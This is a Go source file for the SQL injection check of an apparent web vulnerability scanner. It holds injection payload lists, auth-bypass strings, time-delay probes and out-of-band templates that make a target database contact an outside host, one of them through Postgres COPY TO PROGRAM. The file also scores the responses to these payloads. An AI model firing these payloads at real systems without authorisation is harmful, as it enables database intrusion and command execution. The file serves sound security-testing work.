package checks

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"github.com/Zer0Daemon/tachyon/internal/engine"
	"github.com/Zer0Daemon/tachyon/internal/httpx"
	"github.com/Zer0Daemon/tachyon/internal/oob"
	"github.com/Zer0Daemon/tachyon/types"
)

type SQLInjection struct{}

func NewSQLInjection() *SQLInjection { return &SQLInjection{} }

func (s *SQLInjection) ID() string          { return "S-001" }
func (s *SQLInjection) Name() string        { return "SQLi Scanner" }
func (s *SQLInjection) Description() string { return "Fuzzes parameters and request bodies for SQL injection" }

// sqliPayloads is an expanded set covering error-based, boolean-based,
// UNION probes, auth-bypass classics, and DB-specific patterns.
var sqliPayloads = []string{
	// --- Error-based: quote / quote-comment triggers ---
	"'",
	"''",
	"';--",
	"'#",
	"\" --",
	");--",
	"'||'1'='1",

	// --- Boolean-based ---
	"' OR '1'='1",
	"' OR 1=1--",
	"' OR 1=1#",
	"\" OR \"1\"=\"1",
	"') OR ('1'='1",
	"' OR 'x'='x",
	"1 OR 1=1",
	"' AND 1=1--",
	"' AND 1=2--",

	// --- Auth-bypass classics ---
	"admin'--",
	"' OR 1=1 LIMIT 1--",
	"') OR '1'='1'--",
	"\" OR 1=1 --",
	"') OR 1=1 --",

	// --- UNION structure probes ---
	"' UNION SELECT NULL--",
	"' UNION SELECT NULL,NULL--",
	"' UNION SELECT NULL,NULL,NULL--",

	// --- DB-specific ---
	"'||CHR(113)||'",           // Oracle character injection
	"' AND SLEEP(0)--",         // MySQL zero-sleep (tests parser without delay)
	"'; SELECT pg_sleep(0)--",  // Postgres zero-sleep
	"' AND 1=CONVERT(int,'a')--", // MSSQL type-error probe
}

func (s *SQLInjection) Run(ctx context.Context, client *httpx.Client, ep engine.Endpoint) ([]types.Finding, []engine.Endpoint, error) {
	base, err := url.Parse(ep.URL)
	if err != nil {
		return nil, nil, nil
	}

	params := ExtractParams(base)
	names := make([]string, 0, len(params))
	for _, p := range params {
		names = append(names, p.Name)
	}

	// Fire DB-level OOB probes. MySQL LOAD_FILE, Postgres COPY PROGRAM,
	// and MSSQL xp_cmdshell/xp_dirtree can all generate out-of-band
	// interactions when the injection point reaches a sufficiently
	// privileged query.
	s.fireOOB(ctx, client, base, names)

	// ----------------------------------------------------------------
	// Baseline request for differential analysis.
	// ----------------------------------------------------------------
	baseStart := time.Now()
	baseResp, _ := client.Get(ctx, ep.URL)
	baseRTT := time.Since(baseStart)
	baseLen, baseCode := 0, 0
	if baseResp != nil {
		baseLen = len(baseResp.Body)
		baseCode = baseResp.StatusCode
	}

	// ----------------------------------------------------------------
	// Phase A: GET parameter fuzzing.
	// ----------------------------------------------------------------
	for _, p := range params {
		for _, payload := range sqliPayloads {
			u := *base
			q := u.Query()
			q.Set(p.Name, payload)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()

			start := time.Now()
			rsp, err := client.Get(ctx, u.String())
			rtt := time.Since(start)
			if err != nil {
				continue
			}

			sig := isSQLInjectionVulnerable(rsp)
			diff := differentialSignal(baseCode, baseLen, baseRTT, rsp.StatusCode, len(rsp.Body), rtt)
			if !sig && !diff.moderate && !diff.strong {
				continue
			}

			// Require 2 signals before emitting a finding. Cheap signals
			// first (status/error + stability), escalate to directional
			// and boolean only when still under the threshold.
			sigs := sqlSignals{errorSig: sig, diffStrong: diff.strong, diffModerate: diff.moderate}
			sigs.stable = s.stabilityConfirm(ctx, client, u.String())
			if sigs.count() < 2 {
				sigs.directional = s.directionalConfirm(ctx, client, *base, p, payload)
			}
			if sigs.count() < 2 {
				sigs.boolean = s.booleanConfirm(ctx, client, *base, p)
			}
			if sigs.count() < 2 {
				continue
			}

			return []types.Finding{s.buildFinding(ctx, client, ep.URL, u.String(), p, payload, "GET", rsp, baseCode, baseLen, baseRTT, rtt, sigs)}, nil, nil
		}
	}

	// ----------------------------------------------------------------
	// Phase B: POST body fuzzing — form-encoded and JSON.
	// ----------------------------------------------------------------
	for _, p := range params {
		for _, payload := range sqliPayloads {
			for _, bodyType := range []string{"form", "json"} {
				if f := s.tryPostPayload(ctx, client, base.String(), p.Name, payload, bodyType); f != nil {
					return []types.Finding{*f}, nil, nil
				}
			}
		}
	}

	return nil, nil, nil
}

// sqliOOBTemplates are DB-specific payloads whose side effect is an
// outbound network lookup — MySQL LOAD_FILE on a UNC path, MSSQL
// xp_dirtree, Postgres COPY PROGRAM, and Oracle UTL_HTTP.
var sqliOOBTemplates = []string{
	// MSSQL xp_dirtree over SMB
	`';EXEC master..xp_dirtree '\\%s\a'--`,
	// MySQL LOAD_FILE with DNS-resolvable UNC
	`' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\','%s','\\\\a'))--`,
	// Postgres COPY PROGRAM (needs superuser, but worth trying)
	`'; COPY (SELECT '') TO PROGRAM 'nslookup %s'--`,
	// Oracle UTL_HTTP.REQUEST
	`' OR UTL_HTTP.REQUEST('http://%s')=''--`,
	// Generic in-band SELECT that some ORMs will expand
	`' OR 1=(SELECT LOAD_FILE(CONCAT('\\\\','%s','\\a')))--`,
}

func (s *SQLInjection) fireOOB(ctx context.Context, client *httpx.Client, base *url.URL, params []string) {
	provider := client.OOB()
	if provider == nil || !provider.Enabled() {
		return
	}
	for _, param := range params {
		for _, tmpl := range sqliOOBTemplates {
			if ctx.Err() != nil {
				return
			}
			payload, ok := oob.MintFor(provider, oob.Context{
				CheckID: "S-001",
				URL:     base.String(),
				Method:  http.MethodGet,
				Param:   param,
			})
			if !ok {
				return
			}
			injected := fmt.Sprintf(tmpl, payload.Domain)
			u := *base
			q := u.Query()
			q.Set(param, injected)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()
			_, _ = client.Get(ctx, u.String())
		}
	}
}

// tryPostPayload sends a single POST request with the payload in the body (form or JSON).
func (s *SQLInjection) tryPostPayload(ctx context.Context, client *httpx.Client, targetURL, param, payload, bodyType string) *types.Finding {
	var body string
	var ct string

	switch bodyType {
	case "json":
		body = fmt.Sprintf(`{"%s":%q}`, param, payload)
		ct = "application/json"
	default:
		body = url.Values{param: {payload}}.Encode()
		ct = "application/x-www-form-urlencoded"
	}

	req, err := http.NewRequest(http.MethodPost, targetURL, bytes.NewBufferString(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", ct)

	rsp, err := client.Do(ctx, req)
	if err != nil || !isSQLInjectionVulnerable(rsp) {
		return nil
	}

	snippet := firstMatchSnippet(strings.ToLower(string(rsp.Body)), 200)
	return &types.Finding{
		VulnerabilityID: "S-001",
		Severity:        "CRITICAL",
		Description:     fmt.Sprintf("SQLi suspected at %s via POST %s body (Param: %s)", targetURL, bodyType, param),
		Remediation:     "Use parameterised queries/prepared statements and validate all input.",
		Request:         types.ScanRequest{URL: targetURL, Method: http.MethodPost},
		HTTPResponse:    rsp.Body,
		Verification:    types.Verification{Status: "suspected", Confidence: 0.80, Method: "post-body+error-signature"},
		Evidence: []types.Evidence{{
			URL:        targetURL,
			StatusCode: rsp.StatusCode,
			Snippet:    snippet,
			Notes:      fmt.Sprintf("method=POST param=%s body_type=%s inj_code=%d inj_len=%d", param, bodyType, rsp.StatusCode, len(rsp.Body)),
		}},
	}
}

// sqlSignals tracks every independent detection signal we've gathered
// for a candidate injection. The 2-signals-to-emit rule operates on
// count(), and the confidence / status decision in buildFinding maps
// off the specific bits — not every signal carries the same weight.
type sqlSignals struct {
	errorSig     bool
	diffStrong   bool // status-code flip vs baseline — strong by itself
	diffModerate bool // length delta only — never sufficient on its own
	stable       bool
	directional  bool
	boolean      bool
	timeBased    bool
}

// count returns the number of injection-evidence signals present.
// diffModerate is NOT counted: length deltas alone are too noisy to
// stand in as a signal under the 2-signal rule. stable IS counted
// because a reproducible anomaly is much better than a flaky one,
// but buildFinding caps confidence when stable is the only partner.
func (s sqlSignals) count() int {
	n := 0
	for _, b := range []bool{s.errorSig, s.diffStrong, s.stable, s.directional, s.boolean, s.timeBased} {
		if b {
			n++
		}
	}
	return n
}

// injectionEvidence returns true when we have at least one signal that
// directly evidences injection (not just response variability). errorSig,
// directional, boolean, and timeBased all qualify; diff and stable do
// not — a page can differ run-to-run or stay stable without any actual
// injection happening.
func (s sqlSignals) injectionEvidence() bool {
	return s.errorSig || s.directional || s.boolean || s.timeBased
}

// buildFinding constructs a finding from pre-collected signals. The
// caller has already gated on `signals >= 2`; this function only
// decides status, confidence, and method-string.
func (s *SQLInjection) buildFinding(
	ctx context.Context, client *httpx.Client,
	epURL, injURL string, p Param, payload, method string,
	rsp *httpx.Response,
	baseCode, baseLen int, baseRTT, rtt time.Duration,
	sigs sqlSignals,
) types.Finding {
	param := p.Name
	base, _ := url.Parse(epURL)

	// Time-based confirmation happens last because it's the most
	// expensive; only run it if we still have budget.
	if !sigs.timeBased {
		if deadline, ok := ctx.Deadline(); ok && time.Until(deadline) > 8*time.Second {
			if s.timeBasedConfirm(ctx, client, *base, p) {
				sigs.timeBased = true
			}
		}
	}

	// Method string lists every contributing signal for traceability.
	parts := make([]string, 0, 6)
	if sigs.errorSig {
		parts = append(parts, "error-signature")
	}
	if sigs.diffStrong {
		parts = append(parts, "differential-strong")
	} else if sigs.diffModerate {
		parts = append(parts, "differential-moderate")
	}
	if sigs.stable {
		parts = append(parts, "stable")
	}
	if sigs.directional {
		parts = append(parts, "directional")
	}
	if sigs.boolean {
		parts = append(parts, "boolean")
	}
	if sigs.timeBased {
		parts = append(parts, "time-based")
	}
	methodStr := strings.Join(parts, "+")

	// Confidence ladder. The gate guarantees count() >= 2; the question
	// here is how strong those two+ signals are.
	status := "suspected"
	conf := 0.75

	switch {
	case sigs.timeBased:
		// Time-based is essentially proof of code execution on the DB.
		status = "verified"
		conf = 0.95
	case sigs.boolean && sigs.errorSig:
		// Two independent injection-evidence signals — gold standard.
		status = "verified"
		conf = 0.94
	case sigs.count() >= 3 && sigs.injectionEvidence():
		status = "verified"
		conf = 0.92
	case sigs.boolean || sigs.directional:
		conf = 0.85
	case sigs.errorSig:
		conf = 0.82
	}

	// Diff-lean cap: when no injection-evidence signal is present, the
	// combined signal is "the response is different and reproducible"
	// — worth reporting but explicitly uncertain. Cap confidence low
	// and never mark verified.
	if !sigs.injectionEvidence() {
		if conf > 0.60 {
			conf = 0.60
		}
		status = "suspected"
	}

	u, _ := url.Parse(injURL)
	reqURL := injURL
	if u != nil {
		reqURL = u.String()
	}

	return types.Finding{
		VulnerabilityID: "S-001",
		Severity:        "CRITICAL",
		Description:     fmt.Sprintf("SQLi %s at %s (Param: %s)", status, epURL, param),
		Remediation:     "Use parameterised queries/prepared statements and validate all input.",
		Request:         types.ScanRequest{URL: reqURL, Method: method},
		HTTPResponse:    rsp.Body,
		Verification:    types.Verification{Status: status, Confidence: conf, Method: methodStr},
		Evidence: []types.Evidence{{
			URL:        reqURL,
			StatusCode: rsp.StatusCode,
			Snippet:    firstMatchSnippet(strings.ToLower(string(rsp.Body)), 200),
			Notes: fmt.Sprintf(
				"param=%s base_code=%d base_len=%d base_rtt=%s inj_code=%d inj_len=%d inj_rtt=%s signals=%d stable=%t directional=%t boolean=%t time_based=%t",
				param, baseCode, baseLen, baseRTT, rsp.StatusCode, len(rsp.Body), rtt, sigs.count(), sigs.stable, sigs.directional, sigs.boolean, sigs.timeBased,
			),
		}},
	}
}

// ---------------------------------------------------------------------------
// Confirmation helpers
// ---------------------------------------------------------------------------

type diffInfo struct {
	moderate bool
	strong   bool
}

// differentialSignal compares a candidate response against the baseline.
// Only a status-code change ever earns the "strong" flag — large length
// deltas on their own correlate poorly with actual injection (dynamic
// content, pagination, ads, A/B variants all create them), so they
// remain "moderate" and must be corroborated by another signal under
// the 2-signal rule.
func differentialSignal(baseCode, baseLen int, baseRTT time.Duration, injCode, injLen int, injRTT time.Duration) diffInfo {
	if baseCode != 0 && injCode != baseCode {
		return diffInfo{moderate: true, strong: true}
	}
	if baseLen > 0 {
		delta := float64(abs(injLen-baseLen)) / float64(baseLen)
		if delta > 0.35 {
			return diffInfo{moderate: true}
		}
		if delta > 0.20 {
			return diffInfo{moderate: true}
		}
	}
	if baseRTT > 0 && injRTT > baseRTT+800*time.Millisecond {
		return diffInfo{moderate: true}
	}
	return diffInfo{}
}

func (s *SQLInjection) stabilityConfirm(ctx context.Context, client *httpx.Client, injectedURL string) bool {
	r1, err1 := client.Get(ctx, injectedURL)
	if err1 != nil || r1 == nil {
		return false
	}
	r2, err2 := client.Get(ctx, injectedURL)
	if err2 != nil || r2 == nil {
		return false
	}
	if r1.StatusCode != r2.StatusCode {
		return false
	}
	if isSQLInjectionVulnerable(r1) && isSQLInjectionVulnerable(r2) {
		return true
	}
	return bodiesSimilar(r1.Body, r2.Body)
}

func (s *SQLInjection) directionalConfirm(ctx context.Context, client *httpx.Client, base url.URL, p Param, payload string) bool {
	benignU := base
	qb := benignU.Query()
	qb.Set(p.Name, BaselineValue(p))
	qb.Set("_tachyon", randomHex(6))
	benignU.RawQuery = qb.Encode()

	benignStart := time.Now()
	benignRsp, err := client.Get(ctx, benignU.String())
	benignRTT := time.Since(benignStart)
	if err != nil || benignRsp == nil {
		return false
	}

	injU := base
	qi := injU.Query()
	qi.Set(p.Name, payload)
	qi.Set("_tachyon", randomHex(6))
	injU.RawQuery = qi.Encode()

	injStart := time.Now()
	injRsp, err := client.Get(ctx, injU.String())
	injRTT := time.Since(injStart)
	if err != nil || injRsp == nil {
		return false
	}

	if !isSQLInjectionVulnerable(benignRsp) && isSQLInjectionVulnerable(injRsp) {
		return true
	}
	return differentialSignal(benignRsp.StatusCode, len(benignRsp.Body), benignRTT, injRsp.StatusCode, len(injRsp.Body), injRTT).strong
}

// booleanConfirm detects boolean-based SQL injection by triangulating
// three requests: a benign value, the benign value plus `AND 1=1`
// (true), and the benign value plus `AND 1=2` (false). In a vulnerable
// app the true-response matches the benign one (the AND short-circuits
// to TRUE, the original WHERE clause is unchanged) while the false-
// response drifts significantly (the whole WHERE becomes false and
// the row count goes to zero).
//
// Requiring both similarity(benign,true) AND difference(benign,false)
// cuts the usual boolean-diff false-positive path where a page simply
// has variable content across identical requests. Quote/paren contexts
// are tried in turn so at least one closing form matches the server's
// query template.
func (s *SQLInjection) booleanConfirm(ctx context.Context, client *httpx.Client, base url.URL, p Param) bool {
	if ctx.Err() != nil {
		return false
	}

	baseVal := BaselineValue(p)
	benignRsp := s.fetchWithParam(ctx, client, base, p.Name, baseVal)
	if benignRsp == nil {
		return false
	}

	pairs := []struct{ tr, fa string }{
		{baseVal + " AND 1=1", baseVal + " AND 1=2"},
		{baseVal + "' AND '1'='1", baseVal + "' AND '1'='2"},
		{baseVal + "') AND ('1'='1", baseVal + "') AND ('1'='2"},
		{baseVal + "\" AND \"1\"=\"1", baseVal + "\" AND \"1\"=\"2"},
	}

	for _, pair := range pairs {
		if ctx.Err() != nil {
			return false
		}
		tRsp := s.fetchWithParam(ctx, client, base, p.Name, pair.tr)
		if tRsp == nil {
			continue
		}
		fRsp := s.fetchWithParam(ctx, client, base, p.Name, pair.fa)
		if fRsp == nil {
			continue
		}
		// Status-code flip between true and false is a strong signal on
		// its own, but require the benign baseline to agree with the
		// true side so we don't fire on an app that just dislikes one
		// of our quoting styles.
		if tRsp.StatusCode == benignRsp.StatusCode && fRsp.StatusCode != benignRsp.StatusCode {
			return true
		}
		if tRsp.StatusCode != fRsp.StatusCode {
			continue
		}
		if bodiesSimilar(benignRsp.Body, tRsp.Body) && !bodiesSimilar(benignRsp.Body, fRsp.Body) {
			return true
		}
	}
	return false
}

// fetchWithParam issues a GET with a single parameter overridden and a
// cache-busting token attached. Used by booleanConfirm to keep the
// three-way triangulation readable.
func (s *SQLInjection) fetchWithParam(ctx context.Context, client *httpx.Client, base url.URL, name, value string) *httpx.Response {
	u := base
	q := u.Query()
	q.Set(name, value)
	q.Set("_tachyon", randomHex(6))
	u.RawQuery = q.Encode()
	rsp, err := client.Get(ctx, u.String())
	if err != nil {
		return nil
	}
	return rsp
}

// dynamicTokenRxs strip per-request noise before similarity comparison.
// Boolean-diff detection hinges on being able to tell "same logical
// page" from "a row is missing". Without normalization, CSRF tokens,
// timestamps, request IDs, and cache-busting numbers cause bodiesSimilar
// to return false for responses that are logically identical, which
// breaks the `similar(benign,true) && !similar(benign,false)` rule.
var dynamicTokenRxs = []*regexp.Regexp{
	// UUIDs
	regexp.MustCompile(`\b[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\b`),
	// ISO-8601 timestamps (with optional timezone)
	regexp.MustCompile(`\b\d{4}-\d{2}-\d{2}[tT ]\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:[zZ]|[+-]\d{2}:?\d{2})?\b`),
	// Plain dates
	regexp.MustCompile(`\b\d{4}-\d{2}-\d{2}\b`),
	// Long hex blobs (CSRF tokens, session IDs, hashes)
	regexp.MustCompile(`\b[0-9a-f]{16,}\b`),
	// Long numeric IDs (epoch ms, sequence numbers)
	regexp.MustCompile(`\b\d{10,}\b`),
}

var whitespaceRunRx = regexp.MustCompile(`\s+`)

// normalizeBodyForCompare strips dynamic tokens and collapses whitespace
// so similarity comparisons aren't fooled by per-request cosmetics.
// Returns the normalized string; original body is untouched.
func normalizeBodyForCompare(body []byte) string {
	s := strings.ToLower(string(body))
	for _, rx := range dynamicTokenRxs {
		s = rx.ReplaceAllString(s, "")
	}
	s = whitespaceRunRx.ReplaceAllString(s, " ")
	return strings.TrimSpace(s)
}

// bodiesSimilar returns true when two response bodies are close enough
// to be treated as the same logical page, after dynamic-token stripping.
// Works on normalized length: 8% tolerance. Tighter than the raw-body
// version because we've removed the main source of benign drift.
func bodiesSimilar(a, b []byte) bool {
	na := normalizeBodyForCompare(a)
	nb := normalizeBodyForCompare(b)
	la, lb := len(na), len(nb)
	if la == 0 || lb == 0 {
		return la == lb
	}
	maxLen := la
	if lb > maxLen {
		maxLen = lb
	}
	return float64(abs(la-lb))/float64(maxLen) < 0.08
}

func (s *SQLInjection) timeBasedConfirm(ctx context.Context, client *httpx.Client, base url.URL, p Param) bool {
	sleepPayloads := []string{
		"'||(SELECT pg_sleep(2))||'",
		"';WAITFOR DELAY '0:0:2'--",
		"' OR SLEEP(2)--",
	}

	bu := base
	qb := bu.Query()
	qb.Set(p.Name, BaselineValue(p))
	qb.Set("_tachyon", randomHex(6))
	bu.RawQuery = qb.Encode()
	b0 := time.Now()
	if _, err := client.Get(ctx, bu.String()); err != nil {
		return false
	}
	baseRTT := time.Since(b0)

	for _, payload := range sleepPayloads {
		u := base
		q := u.Query()
		q.Set(p.Name, payload)
		q.Set("_tachyon", randomHex(6))
		u.RawQuery = q.Encode()
		t0 := time.Now()
		if _, err := client.Get(ctx, u.String()); err != nil {
			continue
		}
		if time.Since(t0) > baseRTT+1500*time.Millisecond {
			return true
		}
	}
	return false
}

// ---------------------------------------------------------------------------
// Detection helpers
// ---------------------------------------------------------------------------

func isSQLInjectionVulnerable(rsp *httpx.Response) bool {
	if rsp == nil || len(rsp.Body) == 0 {
		return false
	}
	bodyStr := strings.ToLower(string(rsp.Body))

	errorSignatures := []string{
		// --- Generic SQL grammar errors ---
		"sql syntax",
		"syntax error",
		"invalid query",
		"unterminated string",
		"unclosed quotation mark",
		"quoted string not properly terminated",
		"sqlstate[",
		"sqlstate=",
		"sql error:",

		// --- MySQL / MariaDB ---
		"mysql_fetch",
		"you have an error in your sql syntax",
		"warning: mysql",
		"mysql server version for the right syntax",
		"supplied argument is not a valid mysql",
		"mysql_num_rows",
		"column count doesn't match",
		"operand should contain",
		"unknown column",
		"table doesn't exist",
		"er_parse_error",
		"er_bad_field_error",
		"mariadb server version for the right",

		// --- PostgreSQL ---
		"postgresql query",
		"pg_query()",
		"pg_exec()",
		"psql:",
		"invalid input syntax for",
		"unterminated quoted string at or near",
		"pg::syntaxerror",
		"pg::undefinedtable",

		// --- Oracle ---
		"ora-01756",
		"ora-00933",
		"ora-00907",
		"ora-00936",
		"ora-00942",
		"ora-01722",
		"ora-01789",
		"ora-29913",
		"oracle error",
		"oracle driver",

		// --- MSSQL ---
		"odbc sql server driver",
		"microsoft ole db provider for sql server",
		"[microsoft][odbc sql server driver]",
		"microsoft sql native client",
		"unclosed quotation mark after the character string",
		"incorrect syntax near",
		"conversion failed when converting",

		// --- SQLite ---
		"sqlite_error",
		"sqlite3::sqlexception",
		"sqlite3.operationalerror",
		"sqliteexception",
		"unrecognized token:",

		// --- DB2 ---
		"db2 sql error:",
		"sqlcode=-",
		"sqlstate=42",

		// --- Informix / Firebird / Sybase ---
		"dynamic sql error",
		"sqlcode: -",
		"sybase message",
		"unexpected end of command",

		// --- ORM / framework wrappers (often leak the underlying error) ---
		"sequelizedatabaseerror",
		"sequelize database error",
		"queryfailederror",
		"pdo::exec",
		"pdo::prepare",
		"pdoexception",
		"activerecord::statementinvalid",
		"sqlalchemy.exc.",
		"django.db.utils.",
		"java.sql.sqlexception",
		"org.hibernate.exception.",
		"system.data.sqlclient.sqlexception",
	}

	if rsp.StatusCode >= 500 {
		for _, k := range []string{"sequelize", "sqlite", "postgres", "mysql", "odbc", "sql", "database"} {
			if strings.Contains(bodyStr, k) {
				return true
			}
		}
	}

	for _, e := range errorSignatures {
		if strings.Contains(bodyStr, e) {
			return true
		}
	}
	return false
}

func abs(x int) int {
	if x < 0 {
		return -x
	}
	return x
}

func firstMatchSnippet(body string, max int) string {
	if max <= 0 {
		max = 200
	}
	if len(body) > max {
		return body[:max]
	}
	return body
}
